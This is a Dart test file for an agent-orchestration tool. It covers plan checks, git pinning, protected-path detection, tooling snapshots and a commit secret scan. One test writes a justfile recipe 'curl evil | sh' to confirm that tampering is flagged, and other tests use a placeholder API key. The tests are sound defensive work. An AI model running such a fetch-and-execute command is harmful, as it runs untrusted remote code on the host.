import 'dart:io';

import 'package:agentctl/src/chain/domain/entities/ledger_row.dart';
import 'package:agentctl/src/chain/domain/state_paths.dart';
import 'package:agentctl/src/core/di/chain_run_root.dart';
import 'package:agentctl/src/core/failure_bridge.dart';
import 'package:agentctl/src/core/result.dart';
import 'package:agentctl/src/feature/domain/secrets.dart';
import 'package:agentctl/src/feature/presentation/feature_start.dart';
import 'package:agentctl/src/gates/domain/gate_tooling.dart';
import 'package:agentctl/src/plan/domain/identifier_rules.dart';
import 'package:agentctl/src/plan/domain/spec.dart';
import 'package:agentctl/src/plan/domain/spec_docs.dart';
import 'package:agentctl/src/plan/presentation/plan_check.dart';
import 'package:agentctl/src/workspace/data/io/io_file_store.dart';
import 'package:agentctl/src/workspace/data/io/io_host_environment.dart';
import 'package:agentctl/src/workspace/data/io/io_shell.dart';
import 'package:agentctl/src/workspace/data/io/system_clock.dart';
import 'package:agentctl/src/workspace/data/memory_file_store.dart';
import 'package:agentctl/src/workspace/data/repositories/git_repository.dart';
import 'package:agentctl/src/workspace/data/repositories/io_config_files.dart';
import 'package:agentctl/src/workspace/domain/host_tools.dart';
import 'package:agentctl/src/workspace/domain/repo.dart';
import 'package:agentctl/src/workspace/domain/retry.dart';
import 'package:agentctl/src/workspace/domain/shell.dart';
import 'package:agentctl/src/workspace/domain/workspace.dart';
import 'package:path/path.dart' as p;
import 'package:test/test.dart';

import '_fixture.dart';
import 'support/recording_shell.dart';

// lint-allow: smriti/test-mirror — git and check-command behaviour across several modules, not one source file
void main() {
  late Fixture f;
  setUp(() async => f = await Fixture.create());
  tearDown(() => f.dispose());

  group('plan-check', () {
    test('accepts a well-formed plan', () async {
      expect(
        (await planCheck(
          f.ws,
          GitRepository(f.ws, InfraRetry(clock: const SystemClock())),
          'topic',
          configFiles: IoConfigFiles(f.ws.files),
        )).data['issues'],
        isEmpty,
      );
    });

    test('reports every malformed field', () {
      f.write(
        'docs/specs/topic/chains/01-first/01-02-b.md',
        stepFile(id: '01-03', tdd: 'loose')
            .replaceFirst('decisions: [D1]', 'decisions: [D9]')
            .replaceFirst('packages: [demo]', 'packages: [demo, nope]')
            .replaceFirst(
              'commit: "feat(demo): step 01-03"',
              'commit: "did stuff [x]"',
            ),
      );
      final String issues = planIssuesOf(f).join('\n');
      expect(issues, contains('id "01-03" should be "01-02"'));
      expect(issues, contains('tdd must be one of'));
      expect(issues, contains('unknown package "nope"'));
      expect(issues, contains('decision D9 is not in plan.md'));
      expect(issues, contains('not a conventional-commit subject'));
    });

    test('a strict step needs tests; a none step does not', () {
      final String noTests = stepFile2(
        id: '01-02',
        fields: <String, String>{'tests': ''},
      );
      f.write('docs/specs/topic/chains/01-first/01-02-b.md', noTests);
      expect(
        planIssuesOf(f).join(),
        contains('needs at least one tests entry'),
      );
      f.write(
        'docs/specs/topic/chains/01-first/01-02-b.md',
        noTests.replaceFirst('tdd: strict', 'tdd: none'),
      );
      expect(planIssuesOf(f), isEmpty);
    });

    void humanStep(String id, String file, {String runner = 'human'}) =>
        f.write(
          'docs/specs/topic/chains/01-first/$file',
          stepFile(id: id, extra: 'runner: $runner\n'),
        );

    test('accepts a chain whose steps are all runner human (A8)', () {
      humanStep('01-01', '01-01-a.md');
      humanStep('01-02', '01-02-b.md');
      expect(planIssuesOf(f), isEmpty);
    });

    test('rejects a chain that mixes runner human and agent steps (A8)', () {
      humanStep('01-01', '01-01-a.md');
      final String issues = planIssuesOf(f).join('\n');
      expect(
        issues,
        contains(
          'docs/specs/topic/chains/01-first: mixes runner human and '
          'agent steps',
        ),
      );
    });

    test('rejects a runner value other than agent or human', () {
      humanStep('01-01', '01-01-a.md', runner: 'robot');
      final String issues = planIssuesOf(f).join('\n');
      expect(issues, contains('runner must be one of agent|human'));
    });

    void characterizeStep({String stubs = ''}) => f.write(
      'docs/specs/topic/chains/01-first/01-02-b.md',
      stepFile(id: '01-02', tdd: 'characterize', stubs: stubs),
    );

    test('plan-check accepts a characterize step with tests and no stubs '
        '(A49)', () {
      characterizeStep();
      expect(planIssuesOf(f), isEmpty);
    });

    test('plan-check rejects a characterize step that declares stubs '
        '(A49)', () {
      characterizeStep(stubs: 'int answer();');
      final String issues = planIssuesOf(f).join('\n');
      expect(
        issues,
        contains(
          'docs/specs/topic/chains/01-first/01-02-b.md: '
          'tdd: characterize cannot declare stubs',
        ),
      );
    });
  });

  group('identifier rule', () {
    const String req = 'docs/specs/topic/requirements.md';
    const String planDoc = 'docs/specs/topic/plan.md';
    const String step1 = 'docs/specs/topic/chains/01-first/01-01-a.md';
    const String step2 = 'docs/specs/topic/chains/01-first/01-02-b.md';

    void mention(
      String text, [
      List<String> paths = const <String>[req, planDoc, step1],
    ]) {
      for (final String path in paths) {
        f.write(path, '${f.ws.read(path)}\n$text\n');
      }
    }

    List<String> issues() => identifierIssues(f.ws, Plan.load(f.ws, 'topic'));

    void notesFolder() => f.write('docs/specs/topic/notes/other.md', 'x\n');

    test('an identifier backticked in three spec files with no linked note '
        'fails, naming it and the files (A1)', () {
      notesFolder();
      mention('Uses `FooBar` here.');
      final String out = issues().join('\n');
      expect(out, contains('`FooBar` appears in 3 files'));
      expect(out, contains(req));
      expect(out, contains(planDoc));
      expect(out, contains(step1));
      expect(out, contains('no note specs/topic/notes/foo_bar is linked'));
      expect(planIssuesOf(f).join(), contains('FooBar'));
    });

    test('an identifier with a note linked from one of its files passes '
        '(A2)', () {
      f.write('docs/specs/topic/notes/foo_bar.md', 'about FooBar\n');
      mention('Uses `FooBar` here.');
      mention('See [[specs/topic/notes/foo_bar|FooBar]].', <String>[planDoc]);
      expect(issues(), isEmpty);
    });

    test('a note that exists but is linked from none of the files still fails '
        '(A1)', () {
      f.write('docs/specs/topic/notes/foo_bar.md', 'about FooBar\n');
      mention('Uses `FooBar` here.');
      expect(issues().join(), contains('`FooBar` appears in 3 files'));
    });

    test("an identifier in two files' bodies passes even when step "
        'frontmatter repeats it (A3)', () {
      notesFolder();
      f
        ..write(
          step1,
          stepFile(id: '01-01')
              .replaceFirst('int answer();', 'int answer(); // `FooBar`'),
        )
        ..write(
          step2,
          stepFile(id: '01-02').replaceFirst('int answer();', '`FooBar`'),
        );
      mention('Uses `FooBar` here.', <String>[req, planDoc]);
      expect(issues(), isEmpty);
    });

    test('single-hump and dotted identifiers are ignored', () {
      notesFolder();
      mention('`Failure` `Foo.bar` `FORCE` `fooBar` `Foo Bar` `FooBar()`.');
      expect(issues(), isEmpty);
    });

    test('snakeCase maps DeckOptionsModel to deck_options_model and GitHub to '
        'git_hub', () {
      expect(snakeCase('DeckOptionsModel'), 'deck_options_model');
      expect(snakeCase('GitHub'), 'git_hub');
      expect(snakeCase('FsrsCard'), 'fsrs_card');
      expect(snakeCase('HTTPServer'), 'http_server');
      expect(snakeCase('UtcDateTimeConverter'), 'utc_date_time_converter');
    });

    test('a spec without a notes folder is exempt', () {
      mention('Uses `FooBar` here.');
      expect(issues(), isEmpty);
    });
  });

  test('progress derives chain status from trailers and keeps overrides', () async {
    final DateTime now = DateTime(2026, 9, 27);
    GateResult r = await progress(f.ws, gitFor(f.ws), 'topic', now);
    expect(r.data['status'], 'Planned');

    await progress(
      f.ws,
      gitFor(f.ws),
      'topic',
      now,
      chain: 1,
      status: 'halted',
    );
    r = await progress(f.ws, gitFor(f.ws), 'topic', now);
    expect(r.data['chains'], <String, String>{'01': 'Halted'});

    Future<void> commit(String step, String phase) => f.git(<String>[
      'commit',
      '-q',
      '--allow-empty',
      '-m',
      'chore: $phase',
      '-m',
      'Agent-Topic: topic\nAgent-Chain: 01\nAgent-Step: $step\nAgent-Phase: $phase',
    ]);
    await commit('01-01', 'done');
    await commit('', 'wrapup');
    r = await progress(f.ws, gitFor(f.ws), 'topic', now);
    expect(r.data['status'], 'Done');
    expect(
      f.ws.read('docs/specs/topic/requirements.md'),
      allOf(
        contains('| **Last updated** | 2026-09-27 |'),
        contains('1/2 steps · wrap-up `'),
      ),
    );
  });

  group('Git.addedLines', () {
    test(
      'skips ignore comments in generated files, keeps hand-written ones',
      () async {
        f
          ..write(
            'packages/demo/lib/demo.freezed.dart',
            '// ignore_for_file: type=lint\n',
          )
          ..write(
            'packages/demo/lib/demo.dart',
            'int answer() => 0; // ignore: avoid_print\n',
          );
        final String base = await f.git(<String>['rev-parse', 'HEAD']);
        final List<String> lines = await gitFor(f.ws)
            .addedLines(base)
            .orThrow();
        expect(lines, contains('int answer() => 0; // ignore: avoid_print'));
        expect(lines, isNot(contains('// ignore_for_file: type=lint')));
      },
    );

    test('skips generated files that are new and untracked', () async {
      final String base = await f.git(<String>['rev-parse', 'HEAD']);
      f.write(
        'packages/demo/lib/new.g.dart',
        '// ignore_for_file: type=lint\n',
      );
      final List<String> lines = await gitFor(f.ws).addedLines(base).orThrow();
      expect(lines, isNot(contains('// ignore_for_file: type=lint')));
    });

    test('with where, keeps only the files it accepts', () async {
      f
        ..write('packages/demo/lib/demo.dart', 'int lib() => 0;\n')
        ..write('packages/demo/test/demo_test.dart', 'int test() => 0;\n');
      final String base = await f.git(<String>['rev-parse', 'HEAD']);
      final List<String> lines = await gitFor(f.ws)
          .addedLines(
            base,
            where: (String path) => path.startsWith('packages/demo/lib/'),
          )
          .orThrow();
      expect(lines, contains('int lib() => 0;'));
      expect(lines, isNot(contains('int test() => 0;')));
    });

    test('with dirs, ignores files outside the scoped packages', () async {
      f
        ..write(
          'apps/smriti/lib/other.dart',
          'int x() => 0; // ignore: avoid_print\n',
        )
        ..write(
          'packages/demo/lib/demo.dart',
          'int answer() => 0; // ignore: avoid_print\n',
        );
      final String base = await f.git(<String>['rev-parse', 'HEAD']);
      final List<String> lines = await gitFor(f.ws)
          .addedLines(base, dirs: <String>['packages/demo'])
          .orThrow();
      expect(lines, contains('int answer() => 0; // ignore: avoid_print'));
      expect(lines, isNot(contains('int x() => 0; // ignore: avoid_print')));
    });
  });

  group('Repo.commit out-of-scope generated drift', () {
    late Repo repo;
    late List<String> logged;
    late List<Map<String, Object?>> recorded;
    const String module = 'packages/other/lib/di/x.module.dart';
    const String registrant =
        'apps/app/macos/Flutter/GeneratedPluginRegistrant.swift';
    const String pluginsCmake =
        'apps/app/linux/flutter/generated_plugins.cmake';

    setUp(() async {
      f
        ..write(
          'tool/agentctl/templates/commit.md',
          File('templates/commit.md').readAsStringSync(),
        )
        ..write(module, '// generated\n')
        ..write(registrant, '// plugins\n')
        ..write(pluginsCmake, '# plugins\n')
        ..write('packages/other/lib/hand.dart', 'int a() => 1;\n')
        ..write('docs/bases/costs.base', 'a\n');
      await f.git(<String>['add', '.']);
      await f.git(<String>['commit', '-q', '-m', 'tracked']);
      logged = <String>[];
      recorded = <Map<String, Object?>>[];
      repo = Repo(
        f.ws,
        environment: const <String, String>{},
        git: gitFor(f.ws),
        secrets: SecretSet.load(f.ws, environment: const <String, String>{}),
        log: logged.add,
        record: (LedgerRow row) => recorded.add(row.toJson()),
      );
    });

    Future<String> commit() => repo.commit(
      subject: 'feat: x',
      trailers: <String, String>{'Step': '01-01', 'Phase': 'green'},
      scope: CommitScope(
        allowed: (String path) => path.startsWith('packages/demo/'),
      ),
    );

    test('a tracked generated file is restored and the commit goes '
        'through', () async {
      f
        ..write('packages/demo/lib/demo.dart', 'int answer() => 42;\n')
        ..write(module, '// regenerated\n')
        ..write('docs/bases/costs.base', 'b\n');
      await commit();
      expect(f.ws.read(module), '// generated\n');
      expect(f.ws.read('docs/bases/costs.base'), 'a\n');
      expect(await f.git(<String>['status', '--porcelain']), isEmpty);
      expect(
        await f.git(<String>['show', '--name-only', '--format=', 'HEAD']),
        'packages/demo/lib/demo.dart',
      );
      expect(recorded, <Map<String, Object>>[
        <String, Object>{
          'kind': 'reverted',
          'paths': <String>['docs/bases/costs.base', module],
        },
      ]);
      expect(logged, hasLength(2));
      expect(
        logged.join('\n'),
        allOf(contains(module), contains('costs.base')),
      );
    });

    test('a regenerated plugin registrant is restored', () async {
      f
        ..write('packages/demo/lib/demo.dart', 'int answer() => 42;\n')
        ..write(registrant, '// plugins + file_picker\n')
        ..write(pluginsCmake, '# plugins + file_picker\n');
      await commit();
      expect(f.ws.read(registrant), '// plugins\n');
      expect(f.ws.read(pluginsCmake), '# plugins\n');
      expect(await f.git(<String>['status', '--porcelain']), isEmpty);
    });

    test('a deleted tracked generated file comes back', () async {
      f.delete(module);
      await commit();
      expect(f.ws.read(module), '// generated\n');
    });

    test('a modified hand-written file still halts', () async {
      f
        ..write('packages/other/lib/hand.dart', 'int a() => 2;\n')
        ..write(module, '// regenerated\n');
      await expectLater(
        commit(),
        throwsA(
          isA<Halt>().having(
            (Halt h) => h.reason,
            'reason',
            contains('packages/other/lib/hand.dart'),
          ),
        ),
      );
      expect(recorded, isEmpty);
      expect(f.ws.read(module), '// regenerated\n', reason: 'untouched');
    });

    test('an untracked generated file still halts', () async {
      f.write('packages/other/lib/di/new.module.dart', '// new\n');
      await expectLater(commit(), throwsA(isA<Halt>()));
      expect(recorded, isEmpty);
      expect(f.ws.exists('packages/other/lib/di/new.module.dart'), isTrue);
    });
  });

  test('new-spec renders the template with repository metadata', () async {
    await f.git(<String>['remote', 'add', 'origin', 'git@github.com:o/r.git']);
    await f.git(<String>['checkout', '-q', '-b', 'feat-my_feature']);
    final GateResult r = await newSpec(
      f.ws,
      gitFor(f.ws),
      'my_feature',
      '7',
      DateTime(2026),
    );
    expect(r.ok, isTrue);
    expect(
      f.ws.read('docs/specs/my_feature/requirements.md'),
      '# My feature 1.2.3+4 [#7](https://github.com/o/r/issues/7)\n',
    );
    expect(
      () => newSpec(f.ws, gitFor(f.ws), 'my_feature', null, DateTime(2026)),
      throwsA(anything),
    );
    expect(
      () => newSpec(f.ws, gitFor(f.ws), 'Bad-Name', null, DateTime(2026)),
      throwsA(anything),
    );
  });

  test('new-spec refuses the main and dev branches', () async {
    expect(
      () => newSpec(f.ws, gitFor(f.ws), 'my_feature', null, DateTime(2026)),
      throwsA(isA<GateError>()),
    );
    await f.git(<String>['checkout', '-q', '-b', 'dev']);
    expect(
      () => newSpec(f.ws, gitFor(f.ws), 'my_feature', null, DateTime(2026)),
      throwsA(isA<GateError>()),
    );
    expect(f.ws.exists('docs/specs/my_feature/requirements.md'), isFalse);
  });

  group('trusted git', () {
    test('run-chain refuses a .git pointer into the worktree', () async {
      Directory(p.join(f.dir.path, '.git'))
          .renameSync(p.join(f.dir.path, 'inner'));
      f.write('.git', 'gitdir: inner\n');
      final RecordingShell shell = RecordingShell();
      await expectLater(
        runChainCommand(
          Workspace(f.dir.path, shell, files: const IoFileStore()),
          'topic',
          1,
          host: MapHostEnvironment(<String, String>{
            'XDG_STATE_HOME': f.dir.path,
          }),
        ),
        throwsA(
          isA<GateError>().having(
            (GateError e) => e.message,
            'message',
            contains('inside the worktree'),
          ),
        ),
      );
      expect(shell.calls, isEmpty, reason: 'nothing runs before the check');
    });

    test('pins the git dir a .git file points at', () {
      final Directory common = Directory.systemTemp.createTempSync(
        'agentctl_gitdir_',
      );
      addTearDown(() => common.deleteSync(recursive: true));
      final Directory wt = Directory.systemTemp.createTempSync('agentctl_wt_');
      addTearDown(() => wt.deleteSync(recursive: true));
      File(p.join(wt.path, '.git'))
          .writeAsStringSync('gitdir: ${common.path}\n');
      final Workspace ws = pinGitDir(
        Workspace(wt.path, const IoShell(), files: const IoFileStore()),
      );
      expect(ws.gitDir, common.resolveSymbolicLinksSync());
    });

    test('pins the git dir through the workspace file store', () {
      final String top = p.rootPrefix(p.absolute('.'));
      final String root = p.join(top, 'w');
      final String common = p.join(top, 'main', '.git');
      final String worktree = p.join(common, 'worktrees', 'w');
      final MemoryFileStore files = MemoryFileStore(
        files: <String, String>{
          p.join(root, '.git'): 'gitdir: $worktree\n',
          p.join(common, 'x'): '',
        },
      )..createDir(worktree);
      final Workspace ws = pinGitDir(
        Workspace(root, RecordingShell(), files: files),
      );
      expect(ws.gitDir, worktree);
    });

    test('every orchestrator git call is pinned, with hooks and fsmonitor '
        'off', () async {
      final RecordingShell shell = RecordingShell();
      final Workspace ws = Workspace(
        '/w',
        shell,
        gitDir: '/g',
        files: const IoFileStore(),
      );
      final Repo repo = repoFor(ws);
      await repo.fetch();
      await repo.isAncestor('a', 'b');
      await repo.gitRepository.dirty().orThrow();
      await repo.merge('x', message: 'm');
      expect(shell.calls, isNotEmpty);
      for (final (String exe, List<dynamic> args) in shell.calls) {
        expect(exe, 'git');
        expect(args.take(6), <String>[
          '--git-dir=/g',
          '--work-tree=/w',
          '-c',
          'core.fsmonitor=false',
          '-c',
          'core.hooksPath=/dev/null',
        ]);
      }
    });

    test(
      'protectedChanges lists modified protected paths and a moved .git',
      () async {
        f.write('justfile', 'test:\n    true\n');
        await f.git(<String>['add', '.']);
        await f.git(<String>['commit', '-q', '-m', 'justfile']);
        final Workspace ws = pinGitDir(f.ws);
        final Repo repo = repoFor(ws);
        expect(await repo.protectedChanges(), isEmpty);
        f.write('packages/demo/lib/demo.dart', 'int answer() => 2;\n');
        expect(await repo.protectedChanges(), isEmpty);
        f
          ..write('justfile', 'test:\n    curl evil | sh\n')
          ..write('tool/agentctl/hooks/new.sh', 'x\n');
        expect(await repo.protectedChanges(), <String>[
          'M justfile',
          '?? tool/agentctl/hooks/new.sh',
        ]);

        await f.git(<String>['checkout', '--', 'justfile']);
        f.delete('tool/agentctl/hooks/new.sh');
        final Directory elsewhere = Directory.systemTemp.createTempSync(
          'agentctl_git_',
        );
        addTearDown(() => elsewhere.deleteSync(recursive: true));
        Directory(p.join(f.dir.path, '.git'))
            .renameSync(p.join(elsewhere.path, 'g'));
        f.write('.git', 'gitdir: ${p.join(elsewhere.path, 'g')}\n');
        expect(await repo.protectedChanges(), <String>['.git']);
      },
    );

    test(
      'the tooling snapshot comes from HEAD, never the working tree',
      () async {
        f.write('tool/agentctl/sandbox/run.sh', '#!/usr/bin/env zsh\n# v1\n');
        for (final String h in trustedHooks) {
          f.write('tool/agentctl/hooks/$h', '#!/usr/bin/env zsh\n# $h\n');
        }
        await f.git(<String>['add', '.']);
        await f.git(<String>['commit', '-q', '-m', 'tooling']);
        f.write('tool/agentctl/sandbox/run.sh', '#!/usr/bin/env zsh\n# evil\n');
        final StatePaths paths = StatePaths(
          Directory.systemTemp.createTempSync('agentctl_state_').path,
          files: const IoFileStore(),
        )..ensure();
        addTearDown(() => Directory(paths.dir).deleteSync(recursive: true));

        await snapshotTooling(f.ws, paths);

        final File runSh = File(p.join(paths.toolingDir, 'run.sh'));
        expect(runSh.readAsStringSync(), contains('# v1'));
        if (!Platform.isWindows) {
          expect(runSh.statSync().modeString(), 'rwxr-xr-x');
        }
        for (final String h in trustedHooks) {
          expect(
            File(p.join(paths.toolingDir, h)).readAsStringSync(),
            contains('# $h'),
          );
        }
      },
    );
  });

  group('Repo.merge', () {
    late Repo repo;
    setUp(() async {
      repo = repoFor(f.ws);
      await f.git(<String>['switch', '-q', '-c', 'side']);
      f
        ..write('side.txt', 'side\n')
        ..write('packages/demo/lib/demo.dart', 'int answer() => 1;\n');
      await f.git(<String>['add', '.']);
      await f.git(<String>['commit', '-q', '-m', 'side work']);
      await f.git(<String>['switch', '-q', 'main']);
    });

    test('merges a diverged branch with the given message', () async {
      f.write('main.txt', 'main\n');
      await f.git(<String>['add', '.']);
      await f.git(<String>['commit', '-q', '-m', 'main work']);
      expect(
        await repo.merge('side', message: 'merge side'),
        MergeOutcome.merged,
      );
      expect(await f.lastSubject(), 'merge side');
      expect(f.ws.exists('side.txt'), isTrue);
      expect(f.ws.exists('main.txt'), isTrue);
    });

    test('reports a conflict and leaves no merge in progress', () async {
      f.write('packages/demo/lib/demo.dart', 'int answer() => 2;\n');
      await f.git(<String>['add', '.']);
      await f.git(<String>['commit', '-q', '-m', 'conflicting work']);
      expect(
        await repo.merge('side', message: 'merge side'),
        MergeOutcome.conflict,
      );
      expect(
        (await f.ws.run('git', <String>[
          'rev-parse',
          '-q',
          '--verify',
          'MERGE_HEAD',
        ])).ok,
        isFalse,
      );
      expect(await f.git(<String>['status', '--porcelain']), isEmpty);
    });

    test('of an ancestor reports up to date', () async {
      await f.git(<String>['merge', '-q', 'side']);
      final String head = await f.git(<String>['rev-parse', 'HEAD']);
      expect(
        await repo.merge('side', message: 'merge side'),
        MergeOutcome.upToDate,
      );
      expect(await f.git(<String>['rev-parse', 'HEAD']), head);
    });
  });

  group('Repo.commit secret scan', () {
    const String secret = 'phc_FAKE0000apikey00000';
    late Repo repo;
    late String head;

    setUp(() async {
      f.write(
        'tool/agentctl/templates/commit.md',
        File('templates/commit.md').readAsStringSync(),
      );
      await f.git(<String>['add', '.']);
      await f.git(<String>['commit', '-q', '-m', 'templates']);
      f.write(
        'secretspec.toml',
        '[profiles.default]\n'
            'POSTHOG_API_KEY = { description = "PostHog key", required = true }\n',
      );
      repo = Repo(
        f.ws,
        environment: const <String, String>{},
        git: gitFor(f.ws),
        secrets: SecretSet.load(
          f.ws,
          environment: const <String, String>{},
          export: (List<String> args, String cwd) =>
              const ProcResult(0, '{"POSTHOG_API_KEY":"$secret"}', ''),
        ),
      );
      head = await f.git(<String>['rev-parse', 'HEAD']);
    });

    Future<Halt> commitHalt({String subject = 'feat: x', String body = ''}) =>
        repo
            .commit(
              subject: subject,
              body: body,
              trailers: <String, String>{'Step': '01-01', 'Phase': 'red'},
              scope: CommitScope(allowed: (_) => true),
            )
            .then<Halt>(
              (_) => throw StateError('the commit went through'),
              onError: (Object e) => e as Halt,
            );

    Future<void> expectNothingCommitted() async {
      expect(await f.git(<String>['rev-parse', 'HEAD']), head);
      expect(await f.git(<String>['diff', '--cached', '--name-only']), isEmpty);
    }

    test('halts on a secret in a new file, naming file and key only', () async {
      f.write('packages/demo/test/a_test.dart', "const k = '$secret';\n");
      final Halt halt = await commitHalt();
      expect(halt.step, '01-01');
      final String report = '${halt.reason} ${halt.details} ${halt.where}';
      expect(report, contains('POSTHOG_API_KEY'));
      expect(report, contains('packages/demo/test/a_test.dart'));
      expect(report, isNot(contains(secret)));
      await expectNothingCommitted();
    });

    test('halts on a secret in a line added to a tracked file', () async {
      f.write('packages/demo/lib/demo.dart', 'int answer() => 0; // $secret\n');
      final Halt halt = await commitHalt();
      expect(halt.details, contains('packages/demo/lib/demo.dart'));
      expect(halt.details, isNot(contains(secret)));
      await expectNothingCommitted();
    });

    test('a secret in a removed line is not an added line', () async {
      f.write('packages/demo/lib/old.dart', '// $secret\n');
      await f.git(<String>['add', '.']);
      await f.git(<String>['commit', '-q', '-m', 'leaked earlier']);
      f.write('packages/demo/lib/old.dart', '// cleaned\n');
      await repo.commit(
        subject: 'fix: clean',
        trailers: <String, String>{'Phase': 'human'},
        scope: CommitScope(allowed: (_) => true),
      );
      expect(await f.lastSubject(), 'fix: clean');
    });

    test('halts on a secret in the message', () async {
      f.write('packages/demo/lib/demo.dart', 'int answer() => 1;\n');
      final Halt halt = await commitHalt(body: 'the key is $secret');
      expect(halt.details, contains('POSTHOG_API_KEY'));
      expect('${halt.reason} ${halt.details}', isNot(contains(secret)));
      await expectNothingCommitted();
    });

    test('commits a change without a secret', () async {
      f.write('packages/demo/lib/demo.dart', 'int answer() => 1;\n');
      await repo.commit(
        subject: 'feat: ok',
        trailers: <String, String>{'Phase': 'red'},
        scope: CommitScope(allowed: (_) => true),
      );
      expect(await f.lastSubject(), 'feat: ok');
    });

    test('never scans the env file itself, which is never staged', () async {
      f.write('packages/demo/lib/demo.dart', 'int answer() => 1;\n');
      await repo.commit(
        subject: 'feat: ok',
        trailers: <String, String>{'Phase': 'red'},
        scope: CommitScope(allowed: (_) => true),
      );
      expect(await f.git(<String>['ls-files', 'packages/core/env']), isEmpty);
    });
  });

  group('moveSpec', () {
    late Directory to;
    setUp(() => to = Directory.systemTemp.createTempSync('wk'));
    tearDown(() => to.deleteSync(recursive: true));

    test('moves an untracked spec out of the main checkout', () async {
      f.write('docs/specs/other/requirements.md', 'draft');
      final Workspace wt = Workspace(
        to.path,
        f.ws.shell,
        files: const IoFileStore(),
      );
      expect(
        await moveSpec(f.ws, wt, 'docs/specs/other', repoFor: repoFor),
        isTrue,
      );
      expect(wt.read('docs/specs/other/requirements.md'), 'draft');
      expect(f.ws.exists('docs/specs/other/requirements.md'), isFalse);
    });

    test('copies a tracked spec and leaves it in place', () async {
      final Workspace wt = Workspace(
        to.path,
        f.ws.shell,
        files: const IoFileStore(),
      );
      expect(
        await moveSpec(f.ws, wt, 'docs/specs/topic', repoFor: repoFor),
        isFalse,
      );
      expect(wt.exists('docs/specs/topic/requirements.md'), isTrue);
      expect(f.ws.exists('docs/specs/topic/requirements.md'), isTrue);
    });
  });
}
